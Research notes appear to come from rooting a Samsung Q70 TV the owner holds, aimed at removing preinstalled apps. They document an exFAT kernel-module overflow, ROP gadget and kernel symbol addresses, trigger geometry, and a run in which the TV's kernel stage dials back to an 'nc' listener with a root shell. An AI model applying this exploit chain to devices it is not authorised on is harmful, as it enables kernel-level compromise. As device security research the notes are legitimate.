# Findings — QN65Q70TAFXZC (CA) on T-NKMAKUC-2743.0

Working notes from the live sessions. Everything here was **measured on the TV**
unless marked *(repo)*. Companion to `FINDINGS.md`, which describes the
reference **FXZA** unit. Read the delta section first: several defaults differ.

Session hardware: TV `10.0.0.60`, host `10.0.0.72` (Ubuntu), DUID from
`0 getduid` = `BDCFU2PBP5YGC`. API `duid` = `uuid:c777d160-…`; `model` =
`20_NIKEM_QTV`; `countryCode` = `CA`; `networkType` = `wireless`.

## Identity gate — PASS (measured)

| Check | Value |
|---|---|
| `/proc/version` | `Linux version 4.1.10 (abuild@B3203DRG) (gcc 6.2.1 20161213 (Tizen/Linaro GCC 6.2.1 2016.12/VDCosmos-20190704 7.13)) #1 SMP PREEMPT Thu Jul 2 08:49:56 UTC 2026` |
| `exfat_core.ko` sha256 | `9905f0dd05deac7431b4e004288e9960ad6150a1f0959ea0506cc20ccc763d48` |
| `exfat_core.ko` md5 | `865db3ef9245ea97bcf265ca592f57c9` |
| `exfat_fs.ko` sha256 | `ecba9abb41246e94310c1f4cefb887e54a3c7f554220e747b71715a0fb6cff42` |

The banner and both module hashes match the repo's reference. That is
**necessary, not sufficient**: the reference unit is FXZA, this one is FXZC, and
firmware strings alone do not prove that kernel gadget addresses and raw-block
offsets transfer. Phase 5.4 (SWU layout + TEE decrypt) is still required before
any write.

## Foothold (measured)

* Injection runs as `uid=901(sdk)`, `context="System"` — **not root**.
* Working host firewall pattern: UFW `default deny incoming`; a single narrow
  rule `allow from 10.0.0.60 to any port 38000 proto tcp` plus
  `foreshell.py --callback-port 38000`. An ephemeral port is dropped by
  default-deny and presents exactly like a TV that never dialled back, so always
  use a fixed permitted port before blaming the TV.
* **`sdb shell '0 applist'` works while injections are refused.** It is the
  special case documented in `docs/methodology/01-foothold.md`; do not read it
  as "the injection is healthy".

## Environment deltas from the reference unit

1. **No `timeout` binary on the TV.** Any payload using `timeout …` fails with
   exit `127`. Use `systemctl --no-block` and `&`/`kill` instead. This alone
   produced several "closed" refusals before it was spotted.
2. **AirPlay is `static`, not disabled, on this unit.**

   | unit | `list-unit-files` | active state |
   |---|---|---|
   | `com.samsung.tv.airplay-service.path` | `static` | — |
   | `com.samsung.tv.airplay-service-2.path` | `static` | — |
   | `com.samsung.tv.airplay-service.service` | `disabled` | `active` |
   | `com.samsung.tv.airplay-service-2.service` | `disabled` | `failed` |

   The repo's debloat v9 notes say these were *inactive* on FXZA. Here AirPlay
   is running out of the box, and the `.path` units are `static` so `disable`
   cannot remove them.
3. Packages: `airplay-app` = `com.samsung.tv.airplay-app`,
   `airplay-service` = `com.samsung.tv.airplay-service`. Third-party streaming
   apps present and **removable candidates** (not removed):
   `MCmYXNxgcu.DisneyPlus`, `rJeHak5zRg.Spotify`, `3KA0pm7a7V.TubiTV`,
   `GHI3a0zMSx.XboxGamePass`, `AQKO41xyKP.AmazonAlexa`,
   `IohB833qj0.Fitplan`, `EMuigH474Q.JillianMichaelsFitnessApp`.
   **Keep as user apps:** `org.tizen.netflix-app`, `org.tizen.primevideo`,
   `9Ur5IzDKqV.TizenYouTube`, `MCmYXNxgcu.DisneyPlus` if the user keeps it —
   confirm per package.
4. **Plex and Jellyfin are NOT installed** on this unit (`0 applist` has no
   match). They must be sideloaded before they can appear on a shelf.
5. Storage: `/opt` (`/dev/mmcblk0p21`, 3.9 GB) is **68 % used, ~1.3 GB free** —
   well past the 70 MB the installer wants.

## Tooling repair (host, this repo)

`tools/foreshell.py` as shipped could not work: it imported
`samsung_tv_root.sdb`, a module that was not in the repository at all.

* Vendored the upstream transport (`chris-ritsen/samsung-tv-root`, commit
  `1f167702fc50b5ae6b51a0195b25139442c7a`, Unlicense, stdlib only) into
  `src/samsung_tv_root/`.
* **Removed the blind command re-execution.** The old `for attempt in range(3)`
  re-injected after *any* failure, including a missing callback — i.e. it could
  run a raw-block write twice. It now retries transport setup only.
* `--recover N` is the single exception, and only when sdb answers
  `SDB injection exited 1: closed`, which proves the TV never ran the command.
  A missing callback is never retried at any `N`.
* The TV command's `[exit:N]` is now the host exit status (it used to return 0
  whenever the callback arrived, even if the command failed).
* `--callback-port`, argument validation, `tvroot-app/foreshell.py` launcher,
  13 offline tests (`python3 -m unittest discover -s tests`).

## Operator note: quote the payload in SINGLE quotes

Passing the command in double quotes lets **this host** expand `$(…)` and
backticks. One census was silently sent as `echo up=21562`. Always:
`foreshell.py 'cat /proc/uptime …'`.

## Pre-root state to preserve

* **2026-12-15 live check:** the kernel identity gate is complete, including
  `exfat_fs.ko` SHA-256
  `ecba9abb41246e94310c1f4cefb887e54a3c7f554220e747b71715a0fb6cff42`.
  AirPlay is active out of the box despite `disabled` unit-file state:
  `com.samsung.tv.airplay-service.service` is `active`, service-2 is `failed`,
  and both static `.path` units are `active`. No AirPlay unit was stopped or
  masked during the read-only census.

* `tests/agent-crash.sh` **fails** against `persistent-hook/agent.sh` v3: a job
  that reboots is replayed every boot (issue #3). Deferred until after root.
* Before any Phase 5 work, `debloat.sh`'s `UNITS`/`STOPS`/`PKGS` must be
  reconciled with the AirPlay decision (see the open question in the session).

## Baseline inventory

`backups/applist-before.txt` (392 packages) and `backups/duid.txt` were taken
before any change.

## Phase 2 finding — these apps are NOT uninstallable (measured)

The runbook assumed Phase 2 uses `sdb uninstall <pkgid>`. On this unit that
cannot work, for two independent reasons:

1. `sdb uninstall` answers `Undefined Error [-999] failed` and **sdb still
   exits 0**. The app list is unchanged afterwards. Never trust that exit code;
   diff `0 applist` instead.
2. Through the injection, `pkgcmd -u -n <pkgid>` says
   `package is not in pkgmgr_info DB` / `package is not installed`, and
   `pkgcmd -s` returns `-999`. These preinstalled tiles (Tubi, Xbox Game Pass,
   Amazon Alexa, Fitplan, Jillian Michaels) are **preload app IDs served by the
   TV's store layer**, not installable packages. This is the same wall recorded
   in `FINDINGS.md` §17.2: *preload packages cannot be uninstalled even as
   root* (`Operation not allowed [-4]`); there the durable route was
   marker-based service disabling.

Consequence: "remove the bloat" before root can only be **deactivation**
(`pkgcmd -D -t app -n <pkg> --uid 5001`, which the repo also observed reverting
itself) or **hiding** them from the launcher/shelf. A real removal is not
available pre-root, if at all.

Do not run `grep -r` over `/usr/share` through the injection: it stalled and
the callback stopped responding. Read specific paths instead.

---

# Phase 5 — root path: what was proven, what is still open

Measured 2026-12-15/16 on the Q70TAFXZC, `T-NKMAKUC-2743.0`. Everything below
is either reproduced on this TV or derived from an image verified by SHA-256.

## 5.1 The debloat is gated on root. Confirmed three times.

| Attempt as `uid 901` (`context="System"`) | Result |
|---|---|
| `systemctl mask background-update.service` | `Failed to mask unit: Access denied` |
| `systemctl mask hbbtv-service.service` | `Failed to mask unit: Access denied` |
| `echo … > /etc/profile.d/probe.sh` | `Read-only file system` |
| `sdb uninstall <preload pkg>` | `Undefined Error [-999]`, **exit 0**, nothing removed |

`/` is a read-only vdfs; `/opt` is `/dev/mmcblk0p21`, `rw`. There is no
non-root route to a persistent mask. `persistent-hook/debloat.sh` and
`hosts.block` are only useful once the profile.d hook exists, and that hook
requires one root write.

Useful for later: `uid 901` **can create** files in `/opt` but **cannot
unlink** them (parent dirs are `root:root 755`).

## 5.2 TEE decryption works on this TV (proven)

The firmware container decrypts through the TV's own TrustZone TA from an
ordinary managed app — `uid 5001`, no capabilities. This is the reusable
capability, independent of the root exploit.

* Client: `tools/tee-client/` (C#, legacy TEEC ABI: 60-byte `TEEC_Operation`,
  12-byte params, one byte per `paramTypes`, shared-memory buffers).
  Installed as **`org.tvroot6.tee`**; remove with `tizen uninstall
  org.tvroot6.tee`.
* **It must target `netcoreapp3.0`.** This TV ships
  `Microsoft.NETCore.App` `2.0.0 / 2.1.0 / 2.1.1 / 2.1.4 / 3.0.0` — there is
  **no 8.0**, so an SDK-default build exits silently having written no log.
* Inputs `toc.bin` + `section.bin` (+ `salt.bin`) go to
  `/opt/usr/home/owner/share/tmp/sdk_tools/profctl/`. The **output must be
  written under that same `profctl/` directory** or `sdb pull` refuses it.
* `sdb pull` whitelist is the `profctl` directory only. Reading the result out
  of a first run: `profctl_teetoc.log` holds a short ciphertext preamble then
  the tree at the `Tizen Software Upgrade Tree Binary Format ver. 1.9` marker.

Results measured here:

| Step | Expected (doc §4) | Measured |
|---|---|---|
| TOC decrypt (3984 B ciphertext) | tree magic | ✅ `ver. 1.9`, all 9 sections, product string `T-NKMAKUC` |
| `uImage` size / `padOK` | `0x6b7110` / `True` | ✅ `7041280 + 16 pad`, `padOK=True` |
| CRC32 | `0xa4af26ca` | ✅ `0xa4af26ca` |
| **SHA-256 of `uImage`** | `72b2673e…6453` | ✅ **identical** |

**This build's kernel is byte-identical to the image the research addresses.**
The `exfat_core.ko` hash also matches (`9905f0dd…d48`), pulled from
`/lib/modules/4.1.10/kernel/exfat_core.ko`. Kept at
`backups/artifacts/exfat_core.ko`.

## 5.3 The §4 address table is correct as written (corrected 2026-12-16)

*The first session recorded the opposite here: that `USB-EXPLOIT.md` §4 was
uniformly 0x40 too low and had to be shifted. That was wrong and is withdrawn.*
`lab-exfat/ADDRESSES-FXZC.md` §0 and §5 have the evidence and the cause. The
short version: the file was read at `VA - 0xc0008000` with no header
adjustment, so every "real" address the first session published was 0x40 too
high. The original table is in git (`07a6245`).

Every entry of §4 decodes as documented at the address as written, asserted on
raw words by `lab-exfat/selfcheck.py`:

| Symbol | VA | Evidence |
|---|---|---|
| `ldm ip,{r2,r3,r4,r7,r8,r9,sl,sp,lr,pc}` | `0xc05455bc` | word `0xe89ce79c`, the only one in the image |
| copy window | `0xc010f424` | `mov r2,r4 ; mov r1,ip ; mov r0,r6 ; blx r3` — unique in 7 MB |
| copy-window epilogue | `0xc010f200` | `mov r0,r5 ; sub sp,fp,#0x28 ; ldm sp,{r4-r11,fp,sp,pc}` |
| `memcpy` | `0xc020b120` | `push {r0,r4,lr}`, `subs r2,r2,#4`, `ands ip,r0,#3` |
| `v7_coherent_kern_range` | `0xc001d808` | `mrc p15,0,r3,c0,c0,1` (CTR) |
| `call_usermodehelper` | `0xc003b87c` | function entry |
| post-copy saver | `0xc04b35d0` | `str r1,[r4,#0x18] ; sub sp,fp,#0x1c ; ldm sp,{r4-r7,fp,sp,pc}` |
| flush wrapper | `0xc00128ec` | `add r1,r4,#0x1c ; mov r0,r4 ; bl 0xc001d808` |
| `schedule_timeout_uninterruptible` | `0xc05330e0` | function entry |
| UEP gate | `0xc01de028` | function entry; its identifying strings are in the image — **do not patch**, see 06 |
| cave | `0xc0008358..0xc0009000` | 3240 zero bytes; live code resumes at `0xc0009000` |
| cave dest / `SAVE_IP` / `FAKE_SP` | `0xc00083d8` / `0xc0008d00` / `0xc0008e00` | inside the cave, zero in the image |

**The first session's figures (`0xc010f464`, `0xc020b160`, `0xc001d848`,
`0xc003b8bc`, `0xc04b3610`, `0xc001292c`, cave `0xc0008398..0xc0009040`,
`0xc0533120`, `0xc01de048`) must not be used.** They are the bytes 0x40 on
from each real one: 16 instructions into a function, and a cave that overruns
live code by 64 bytes.

## 5.4 Symbol sources on this TV

`/proc/kallsyms` does not exist, there is no `System.map`, and `dmesg` exposes
no symbols. `kptr_restrict` is `0` and `/proc/modules` leaks module addresses.

*(Correction 2026-12-16: the first session headed this section "No symbol
source exists on this TV". The image has no ELF symbol table, but it does carry
the kernel's export table — see 5.8. Its `HANDOFF.md` also said "every `bl` is
`0xebfffffe`": the image has 95,645 `bl` instructions with real targets and no
such word; that is true of the `.ko`, not the kernel.)*

`pip` cannot reach the corporate mirror — install `capstone` with
`--index-url https://pypi.org/simple` into a venv.

## 5.5 The vulnerability, at the instruction level

`exfat_core.ko` here carries full symbols. The unsafe copy is in
`exfat_get_uni_name_from_ext_entry` (module off `0x1bc4`, 260 bytes):

```
0x1c40  mov  r3, #0x1e        ; 30 bytes per name entry
0x1c78  ldrh r2, [r1, #2]!    ; UTF-16 character
0x1c80  strh r2, [r3], #2     ; store — no bound check on r3
0x1c88  cmp  r3, r4           ; r4 = uniname + 30*num_ext
0x1c8c  bne  0x1c78
```

`num_ext` is never validated, so the store walks past the destination and
over the caller's saved registers. That is the whole primitive.

Corrected model (verified by disassembly of `0x1bc4–0x1c94`, and asserted on
raw words in `selfcheck.py`): `0x1c4c mla r5, r3(#0x1e), r5, r4` / `0x1c50 sub
r5, r5, #0x1e` give `end = dest + 30*(n-1)`, so the loop is `n-1` iterations.
Each element is written to **its own 30-byte slot** (`0x1c6c mov r3, r4` sets
the cursor, `0x1c70 add r4, r4, #0x1e` advances the slot end) and terminates on
NUL. `num_ext = 67` gives 66 iterations and 1980 bytes, reaching all ten
saved-register slots. Reproduced independently by `lab-exfat/simloop.py`. The
copy leg is raw 16-bit (`ldrh`/`strh`) but each element stops at its first NUL.

*(Correction 2026-12-16: the first session put the destination in
`count_dos_name_entries`. It is `ffsReadDir`'s `uni_name` at `fp - 0x230` — the
`sub r3, fp, #0x230` at `0x2a14` is the argument — and the vulnerable function
is reached only through the filesystem function table (`ldr r4, [ip, #0x1c] ;
blx r4` at `0x2a38`). The frame and the live registers at the pop are in
`lab-exfat/ADDRESSES-FXZC.md` §3.)*

## 5.6 Still open — the hardware run

The write-up gives the trigger geometry (`uniname = fp − 560`, `ip = uniname +
1420`, `num_ext = 67`, 30 bytes per entry, ≥19 arms it). Its builder, blob and
images (`build-nikem-usb.py`, `cave-nikem.bin`, `nikem-usb*.img`) were stripped
by `SANITIZATION.md` ("disk images, compiled payloads"), so the USB image has
to be rebuilt — upstream's tooling is the starting point (see `HANDOFF.md`).
`lab-exfat/exfatgen.py` builds a checksum-valid exFAT image; it is not yet the
trigger. The failure mode is documented as a **boot loop** at `num_ext = 70`.
Nothing has been written to the TV as root, to the stick, and no trigger image
has been built.

## 5.7 WITHDRAWN — "the write-up's ROP gadget does not exist"

*The first session retracted the `ldm ip` gadget, `ip = uniname + 1420`,
`DEST`, `FAKE_SP` and the whole chain here. That retraction was wrong and is
withdrawn. The original text is in git (`07a6245`).*

What is true: `0xc05455bc` is a word (`0xe89ce79c`) inside a table of
big-endian code points, not inside a function. What does not follow: that it
is unusable. The CPU does not check whether an address is "inside a function".
The word is in executable memory, 4-byte aligned, and decodes to exactly
`ldm ip, {r2,r3,r4,r7,r8,r9,sl,sp,lr,pc}`. That makes it a gadget.

The first session's tests did not test the thing in question:

- "0 function prologues in the region" and "cond == AL 153/2048 there vs
  221/256 in code" classify a *region* as data. A gadget is one word.
- "No `ldm` from a controllable base inside a real function loading r2, r3
  and pc": true (there are 45 `ldm ip` words with condition AL in the whole
  image, about what random data gives) and irrelevant, by the same argument.
- Its own listing showed the exact word decoding to the exact instruction at
  `0xc05455fc`, its label for the bytes that are really at `0xc05455bc`.

It also misreported the census: "31,228 LDM-from-`ip` encodings, nearly all
ordinary epilogues" — those are `ldm sp` (31,250 with condition AL); epilogues
load from `sp`.

**Lesson (replacing the first session's): a named gadget needs three checks —
the address is right, the bytes there decode to the instruction, and the
memory is executable. "Is it inside a real function?" is not one of them, and
a mapping mistake can make all of them pass on the wrong bytes.**

What remains genuinely open is unchanged by this section: the chain has not
been run on this TV.

## 5.8 The kernel's export table is in the image

*(Added 2026-12-16.)* The kernel has no ELF symbol table, but it exports
symbols to modules, and each export is an 8-byte `{value, name}` record inside
the image. `kernelimage.exported_symbols()` reads 8,842 of them. It is a symbol
source that needs no disassembly, and a fourth independent confirmation of the
address mapping, because the table names the write-up's addresses:

| Exported symbol | Record | Value = §4 |
|---|---|---|
| `call_usermodehelper` | `0xc0603a08` | `0xc003b87c` |
| `memcpy` | `0xc0606e58` | `0xc020b120` |
| `v7_coherent_kern_range` | `0xc060a6a8` | `0xc001d808` |
| `schedule_timeout_uninterruptible` | `0xc0608510` | `0xc05330e0` |

`selfcheck.py` asserts these four. Look one up with
`mapping_test.py <uImage> --symbol <name>` (for example `commit_creds` =
`0xc0046198`, `prepare_kernel_cred` = `0xc00467e0`). The gadget sites, the
copy window, the savers and the UEP gate are not exported symbols; those rest
on the signature assertions in 5.3.


## 5.9 Measured 2026-12-16: no debloat survives a reboot on this TV

Read-only through the foothold at uptime 395 s, after a reboot:

```
uid=901(sdk) … context="System"
/run/.tvroot-hook, /run/.tvroot-debloat:  No such file or directory
/opt/usr/share/tvroot:                     No such file or directory
effe97f8ec948a15962fc8a1b85a4e1e446352b8c5caae703e1ed0684425e33c  /etc/profile.d/bash_prompt_custom.sh
masks 0
acr.service active
hbbtv-service.service inactive
background-update.service active
contents-recognition-service.service active
vision-data-recognition-service.service active
com.samsung.tv.airplay-service.service active
```

`effe97f8…` is the vendor hash of that file. There has never been a boot
hook on this TV and `/opt/usr/share/tvroot` does not exist, so the first
session's "debloat … persists without root" (its §5.1 had already measured
that it cannot) was carried over from the reference unit. Installed apps
persist; nothing else does. `background-update.service` is active.

## 5.10 Foothold behaviour, measured

`sdb` stayed connected and `sdb shell "0 applist"` answered throughout, while
injections failed with `SDB injection exited 1: closed` and no callback.
After the TV rebooted: first injection worked (uptime 362 s), second worked
(395 s), third refused, and a daemon restart after a 45 s settle did not
recover it. So it is about two operations per TV boot, and a host-side
restart is not the cure the first session's notes suggest.

## 5.11 The image is built and verified (2026-12-16)

`../build/nikem-usb.img`, sha256
`03a937f4e7ac0e19ea5bab06b63ef246c34bd29adca70fcb8e21e7589db0611d`, built
with upstream's `build-nikem-usb.py --profile nikem --beacon
10.0.0.72:38000`. Verified with `lab-exfat/verify_trigger.py` (72/72, own
parser and own replay of the driver loop) and with upstream's `simloop.py`
on the extracted partition, which reproduces `USB-EXPLOIT.md` §5.1's
recorded output line for line. A rebuild gives a byte-identical trigger
partition. The builder's own "simloop verification" step reads the MBR
instead of the partition and passes vacuously. Not run on the TV.

## 5.12 `ip = uniname + 1420` confirmed from this TV; the overflow overruns the stack

`exfat_fs.ko` pulled 2026-12-16: 29,566 B, sha256 `ecba9abb…cff42` (what
§"Identity gate" recorded). `exfat_iterate` is the only caller of `FsReadDir`:
`push {r4-r11,fp,ip,lr,pc} ; sub fp, ip, #4 ; sub sp, sp, #0x36c`, and it
passes `de = fp-0x36c = sp+40`. Through `FsReadDir`'s and `ffsReadDir`'s
frames that is `ip = de+0x310 = uniname+1420`. Asserted in `selfcheck.py`.
Upstream's lab figure (`fp+0x35c`, measured on other modules) was not needed.

Continuing the same arithmetic upward: the top of the scanning thread's
8 KB kernel stack is at `uniname+1708` on the `getdents` path (`iterate_dir`
56 B, the syscall 64 B, `pt_regs` 72 B; `stack_margin.py`). A 1980-byte
overflow therefore ends **272 bytes past the top of the stack**, and the
validated stage's `argv` array is beyond it too. The one documented run on
an identical TV survived that; the documented boot loop (`num_ext = 70`)
overran by 362. Not something any static check of the *image* could show.

Live kernel settings read the same day: `kernel.panic_on_oops = 0`,
`kernel.panic = 0`, no `hung_task_panic` switch.

Foothold: it answered again after 35 minutes without an attempt, so the
refusal is a budget that refills with time rather than a per-boot limit.

Writable by the foothold and persistent: `/opt/media`, `/var/tmp`,
`/home/owner/share/tmp/sdk_tools`. `/tmp` is tmpfs. `/bin/sh` is bash.
A write test left `/opt/share/.tvw` and `/opt/usr/share/.tvw` behind (empty;
the foothold cannot unlink there).

## 5.13 Root on this TV: the first run (2026-12-16)

The user wrote `../build/nikem-usb.img` to the stick (`dd`, then `cmp`
against the image: `VERIFIED`; neither partition mounted on the PC), ran
`nc -lv 38000`, unplugged the TV for 30 s, inserted the stick, powered on.

```
Listening on 0.0.0.0 38000
Connection received on 10.0.0.60 45772
KERNEL-STAGE-OK
bash-3.2# id
uid=0(root) gid=0(root) context="_"
```

* The connection from the TV is made by the kernel stage's first statement,
  so the whole documented chain ran on this TV. `KERNEL-STAGE-OK` is its
  next statement. `uid=0`, SMACK `_`: root.
* `/bin/bash` here is 3.2 (`bash-3.2#`), not the 4.x the write-up describes.
* Not shown: `cat /proc/uptime` never ran (pasted lines arrived joined:
  `cat /proc/uptimeid`), so the uptime at the trigger is unknown.
* Not shown: `/opt/usr/share/tvroot/proof.txt` did not exist when checked.
  The stage gives p2 up to 60 s; whether it mounted later is unknown.
* The user's `dmesg | grep -iE "oops|bug:|…"` printed twenty `sdp_alsa_debug:`
  lines: `debug:` contains `bug:`. Their value is the newest timestamp,
  41 s after boot: no `Oops` / `BUG:` / paging-request / call-trace line
  between then and the command. One run without a visible fault does not
  make the 272-byte stack overrun (§5.12) safe.
* The foothold could not be used to follow up: `nc` holds port 38000, the
  only inbound port the firewall passes.

Record and session notes: `ROOT-FXZC.md`.

### 5.13.1 Follow-up in the root shell, uptime 1014 s

```
1014.22 3328.13
ls: cannot access /opt/usr/share/tvroot/: No such file or directory
/opt/media/: USBDriveA1 USBDriveA2
head: cannot open `/opt/usr/share/tvroot/proof.txt' for reading: No such file or directory
dmesg | grep -E "Oops|kernel BUG|Unable to handle|Internal error|Call trace|corrupt" | grep -v _debug: | tail -15
(no output)
rm -f /opt/share/.tvw /opt/usr/share/.tvw; echo cleaned -> cleaned
```

* No kernel fault line of any kind through 17 minutes after boot, with a
  pattern that cannot match `debug:`. One data point on the stack overrun.
* Both partitions mounted (`USBDriveA1`, `USBDriveA2`); which is which was
  not determined.
* The second stage did not run: `/opt/usr/share/tvroot/` absent. The stage's
  `ls /opt/media/*/stage1.sh` includes the trigger volume's mount point in
  its glob, and the parked thread holds that directory's `i_mutex` (and
  whatever `exfat_iterate` took). Hypothesis, untested: the `ls` blocked
  there and the command substitution never returned. The alternative is that
  the 60 s window closed before p2 mounted.
* The two stray files from the write test are removed.

### 5.13.2 Why the second stage did not run (established)

From the root shell: the three processes still carrying the stage's command
line are 1937 (parent 1, S), 1964 (parent 1937, S, in a restarted wait for a
child) and 1969 (parent 1964, **D**). 1969 has not exec'd `ls` yet. Bash
expands `/opt/media/*/stage1.sh` in that fork before exec, and expanding the
`*` means reading the trigger volume's root directory, whose `i_mutex`
`iterate_dir` holds for the parked thread. Two of 1969's `/proc/<pid>/syscall`
arguments are `0x68732e` (bytes `.sh`) and `0xa` (10 = `strlen("stage1.sh")`).

Also in state D at that moment: `/usr/bin/storaged`, `/usr/bin/media-server`,
`org.tizen.easysetup-daemon`, `com.samsung.tv.dotnet-policy-check`,
`/usr/bin/sfpmd`, `/usr/bin/kfactoryd` and several kernel threads. The first
two are explained by the lock; for the others this TV has no recorded idle
baseline.

Not exposed by this kernel: `/proc/<pid>/wchan`, `/proc/<pid>/stack`,
`/proc/<pid>/task/<tid>/children`. `/proc/<pid>/syscall` is.

Consequences for the session: reading the trigger volume's root blocks until
reboot (so no glob under `/opt/media/*/`), USB mount/unmount handling is
stuck, and the image's second stage can never complete here. If the image is
rebuilt, the stage must name p2's mount point explicitly.
